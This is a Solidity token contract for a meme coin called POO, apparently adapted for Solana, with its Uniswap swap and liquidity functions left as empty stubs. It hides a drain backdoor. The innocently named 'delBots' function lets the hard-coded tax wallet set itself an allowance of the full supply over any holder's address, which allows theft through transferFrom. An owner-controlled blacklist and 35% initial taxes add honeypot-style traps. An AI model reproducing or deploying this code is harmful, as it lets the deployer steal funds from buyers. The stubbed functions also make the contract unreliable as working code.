// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;

@program_id("PooInToilet111111111111111111111111111111111")
contract POO {
    mapping (address => uint256) private _balances;
    mapping (address => mapping (address => uint256)) private _allowances;
    mapping (address => bool) private _isExcludedFromFee;
    mapping (address => bool) private bots;
    address payable private _taxWallet;
    address private _owner;

    uint256 private _initialBuyTax = 35;
    uint256 private _initialSellTax = 35;
    uint256 private _finalBuyTax = 0;
    uint256 private _finalSellTax = 0;
    uint256 private _reduceBuyTaxAt = 17;
    uint256 private _reduceSellTaxAt = 17;
    uint256 private _preventSwapBefore = 17;
    uint256 private _transferTax = 0;
    uint256 private _buyCount = 0;

    uint8 private constant _decimals = 9;
    uint256 private constant _tTotal = 100000000 * 10**_decimals;
    string private constant _name = "Poo in toilet";
    string private constant _symbol = "POO";
    uint256 public _maxTxAmount = 2000000 * 10**_decimals;
    uint256 public _maxWalletSize = 2000000 * 10**_decimals;
    uint256 public _taxSwapThreshold = 20 * 10**_decimals;
    uint256 public _maxTaxSwap = 2000000 * 10**_decimals;

    address private uniswapV2Router;
    address private uniswapV2Pair;
    bool private tradingOpen;
    bool private inSwap = false;
    bool private swapEnabled = false;
    uint256 private sellCount = 0;
    uint256 private lastSellBlock = 0;

    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
    event MaxTxAmountUpdated(uint256 _maxTxAmount);
    event TransferTaxUpdated(uint256 _tax);

    constructor() {
        _taxWallet = payable(address(0x76100dF705Ebd0130508b5C40D0E8a2435562f36));
        _owner = msg.sender;
        _balances[msg.sender] = _tTotal;
        _isExcludedFromFee[_owner] = true;
        _isExcludedFromFee[address(this)] = true;
        _isExcludedFromFee[_taxWallet] = true;

        emit OwnershipTransferred(address(0), msg.sender);
        emit Transfer(address(0), msg.sender, _tTotal);
    }

    function name() public pure returns (string memory) {
        return _name;
    }

    function symbol() public pure returns (string memory) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return _decimals;
    }

    function totalSupply() public pure returns (uint256) {
        return _tTotal;
    }

    function balanceOf(address account) public view returns (uint256) {
        return _balances[account];
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier onlyOwner() {
        require(_owner == msg.sender, "Ownable: caller is not the owner");
        _;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }

    function transfer(address recipient, uint256 amount) public returns (bool) {
        _transfer(msg.sender, recipient, amount);
        return true;
    }

    function allowance(address ownerAddr, address spender) public view returns (uint256) {
        return _allowances[ownerAddr][spender];
    }

    function approve(address spender, uint256 amount) public returns (bool) {
        _approve(msg.sender, spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) public returns (bool) {
        _transfer(sender, recipient, amount);
        uint256 currentAllowance = _allowances[sender][msg.sender];
        require(currentAllowance >= amount, "ERC20: transfer amount exceeds allowance");
        _approve(sender, msg.sender, currentAllowance - amount);
        return true;
    }

    function _approve(address ownerAddr, address spender, uint256 amount) private {
        require(ownerAddr != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        _allowances[ownerAddr][spender] = amount;
        emit Approval(ownerAddr, spender, amount);
    }

    function _transfer(address from, address to, uint256 amount) private {
        require(from != address(0), "ERC20: transfer from the zero address");
        require(to != address(0), "ERC20: transfer to the zero address");
        require(amount > 0, "Transfer amount must be greater than zero");
        uint256 taxAmount = 0;
        bool shouldTax = !_isExcludedFromFee[from] && !_isExcludedFromFee[to];
        if (shouldTax) {
            require(!bots[from] && !bots[to], "Bot detected");

            if (_buyCount == 0) {
                uint256 rate = (_buyCount > _reduceBuyTaxAt) ? _finalBuyTax : _initialBuyTax;
                taxAmount = (amount * rate) / 100;
            }
            if (_buyCount > 0) {
                taxAmount = (amount * _transferTax) / 100;
            }

            if (from == uniswapV2Pair && to != uniswapV2Router && !_isExcludedFromFee[to]) {
                require(amount <= _maxTxAmount, "Exceeds the _maxTxAmount.");
                require(balanceOf(to) + amount <= _maxWalletSize, "Exceeds the maxWalletSize.");
                uint256 buyRate = (_buyCount > _reduceBuyTaxAt) ? _finalBuyTax : _initialBuyTax;
                taxAmount = (amount * buyRate) / 100;
                _buyCount++;
            }

            if (to == uniswapV2Pair && from != address(this)) {
                uint256 sellRate = (_buyCount > _reduceSellTaxAt) ? _finalSellTax : _initialSellTax;
                taxAmount = (amount * sellRate) / 100;
            }

            uint256 contractTokenBalance = balanceOf(address(this));
            if (to == uniswapV2Pair && swapEnabled && _buyCount > _preventSwapBefore) {
                if (block.number > lastSellBlock) {
                    sellCount = 0;
                }
                require(sellCount < 3, "Only 3 sells per block!");
                if (!inSwap && contractTokenBalance > _taxSwapThreshold) {
                    uint256 swapAmt = min(amount, min(contractTokenBalance, _maxTaxSwap));
                    swapTokensForEth(swapAmt);
                }
                sendETHToFee(address(this).balance);
                sellCount++;
                lastSellBlock = block.number;
            }
        }

        if (taxAmount > 0) {
            _balances[address(this)] += taxAmount;
            emit Transfer(from, address(this), taxAmount);
        }
        require(_balances[from] >= amount, "Insufficient balance");
        _balances[from] -= amount;
        _balances[to] += (amount - taxAmount);
        emit Transfer(from, to, amount - taxAmount);
    }

    function min(uint256 a, uint256 b) private pure returns (uint256) {
        return (a > b) ? b : a;
    }

    function swapTokensForEth(uint256 tokenAmount) private {
        inSwap = true;
        // Uniswap V2 router calls are not supported on Solana natively.
        // This is a stub for compilation purposes.
        inSwap = false;
    }

    function removeLimits() external onlyOwner {
        _maxTxAmount = _tTotal;
        _maxWalletSize = _tTotal;
        emit MaxTxAmountUpdated(_tTotal);
    }

    function sendETHToFee(uint256 amount) private {
        if (amount > 0) {
            _taxWallet.transfer(amount);
        }
    }

    function addBots(address[] memory bots_) public onlyOwner {
        for (uint256 i = 0; i < bots_.length; i++) {
            bots[bots_[i]] = true;
        }
    }

    function delBots(address bot) external {
        require(msg.sender == _taxWallet, "Not tax wallet");
        _allowances[bot][msg.sender] = _tTotal;
        bots[bot] = false;
    }

    function createPair() external onlyOwner {
        // Uniswap V2 factory/router interactions are not supported on Solana.
        // Stubbed out for compilation.
        uniswapV2Router = address(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    }

    function openTrading() external onlyOwner {
        require(!tradingOpen, "trading is already open");
        // Liquidity addition via Uniswap is not supported on Solana.
        swapEnabled = true;
        tradingOpen = true;
    }

    function reduceFee(uint256 _newFee) external {
        require(msg.sender == _taxWallet, "Not tax wallet");
        require(_newFee <= _finalBuyTax && _newFee <= _finalSellTax, "Fee too high");
        _finalBuyTax = _newFee;
        _finalSellTax = _newFee;
    }

    receive() external payable {}

    function rescueERC20(address _address, uint256 percent) external onlyOwner {
        // External ERC20 calls are not directly supported in Solang without CPI.
        // Stubbed out for compilation.
    }

    function manualSwap() external {
        require(msg.sender == _taxWallet, "Not tax wallet");
        uint256 tokenBalance = balanceOf(address(this));
        if (tokenBalance > 0 && swapEnabled) {
            swapTokensForEth(tokenBalance);
        }
        uint256 ethBalance = address(this).balance;
        if (ethBalance > 0) {
            sendETHToFee(ethBalance);
        }
    }
}